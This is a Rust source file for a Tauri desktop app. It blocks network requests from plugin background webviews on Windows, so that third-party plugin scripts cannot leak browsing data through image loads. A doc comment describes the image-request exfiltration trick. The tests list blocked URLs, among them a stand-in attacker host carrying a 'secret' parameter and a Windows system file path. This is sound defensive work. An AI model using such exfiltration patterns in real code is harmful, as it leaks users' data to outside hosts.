//! Keeps a plugin's background page off the network.
//!
//! A plugin's background runs third-party JS inside a hidden webview on the
//! app's own origin. The document's Content-Security-Policy stops `fetch` and
//! friends (`connect-src 'self' ipc:`), but it has to allow `img-src https:`
//! for the browser's own pages, and an image request is all it takes to carry
//! data out: `new Image().src = "https://host/?" + whatHistoryLooksLike`. The
//! plugin permissions promise otherwise -- `network` is "not yet available",
//! and the Plugins page warns only when it is requested together with a
//! permission that reads browsing -- so the promise is enforced here, below the
//! page, rather than left to what a policy written for other pages happens to
//! allow.
//!
//! Every request the page makes is answered `403` unless it is for the app
//! itself (its assets and IPC) or does not leave the document (`data:`,
//! `blob:`, `about:`).

use tauri::Url;

/// Whether a plugin background may make this request.
pub fn allowed(url: &str) -> bool {
    let Ok(parsed) = Url::parse(url) else {
        return false;
    };
    match parsed.scheme() {
        "data" | "blob" | "about" | "tauri" => true,
        "http" | "https" => parsed.host_str().is_some_and(crate::url_policy::is_app_host),
        _ => false,
    }
}

/// Attaches the lock to a plugin background webview. Best effort: on a runtime
/// that refuses the filter the page is left as it was, which is how it ran
/// before this existed.
#[cfg(windows)]
pub fn install(platform_webview: tauri::webview::PlatformWebview) {
    use webview2_com::take_pwstr;
    use webview2_com::Microsoft::Web::WebView2::Win32::COREWEBVIEW2_WEB_RESOURCE_CONTEXT_ALL;
    use webview2_com::WebResourceRequestedEventHandler;
    use windows::core::{HSTRING, PWSTR};

    let Ok(core) = (unsafe { platform_webview.controller().CoreWebView2() }) else {
        return;
    };
    let environment = platform_webview.environment();
    if unsafe {
        core.AddWebResourceRequestedFilter(&HSTRING::from("*"), COREWEBVIEW2_WEB_RESOURCE_CONTEXT_ALL)
    }
    .is_err()
    {
        return;
    }

    let handler = WebResourceRequestedEventHandler::create(Box::new(move |_sender, args| {
        let Some(args) = args else { return Ok(()) };
        let Ok(request) = (unsafe { args.Request() }) else {
            return Ok(());
        };
        let mut uri = PWSTR::null();
        if unsafe { request.Uri(&mut uri) }.is_err() {
            return Ok(());
        }
        let url = take_pwstr(uri);
        if url.is_empty() || allowed(&url) {
            return Ok(());
        }
        log::info!(
            "a plugin background tried to reach the network: {}",
            crate::url_policy::normalize_host(&url)
        );
        if let Ok(response) = unsafe {
            environment.CreateWebResourceResponse(
                None,
                403,
                &HSTRING::from("Blocked (plugin network)"),
                &HSTRING::from(""),
            )
        } {
            let _ = unsafe { args.SetResponse(&response) };
        }
        Ok(())
    }));
    let mut token = 0i64;
    let _ = unsafe { core.add_WebResourceRequested(&handler, &mut token) };
}

#[cfg(not(windows))]
pub fn install(_platform_webview: tauri::webview::PlatformWebview) {}

#[cfg(test)]
mod tests {
    use super::allowed;

    #[test]
    fn the_app_itself_and_the_document_are_reachable() {
        assert!(allowed("http://tauri.localhost/plugins.html?bg=notes"));
        assert!(allowed("http://ipc.localhost/plugin_storage_get"));
        assert!(allowed("data:image/png;base64,AAAA"));
        assert!(allowed("blob:http://tauri.localhost/1234"));
        assert!(allowed("about:blank"));
    }

    #[test]
    fn anything_else_is_not() {
        for url in [
            "https://evil.example/?d=secret",
            "http://192.168.0.1/",
            "https://tauri.localhost.evil.example/",
            "ftp://example.com/",
            "file:///C:/Windows/win.ini",
            "not a url",
        ] {
            assert!(!allowed(url), "{url} was allowed");
        }
    }
}
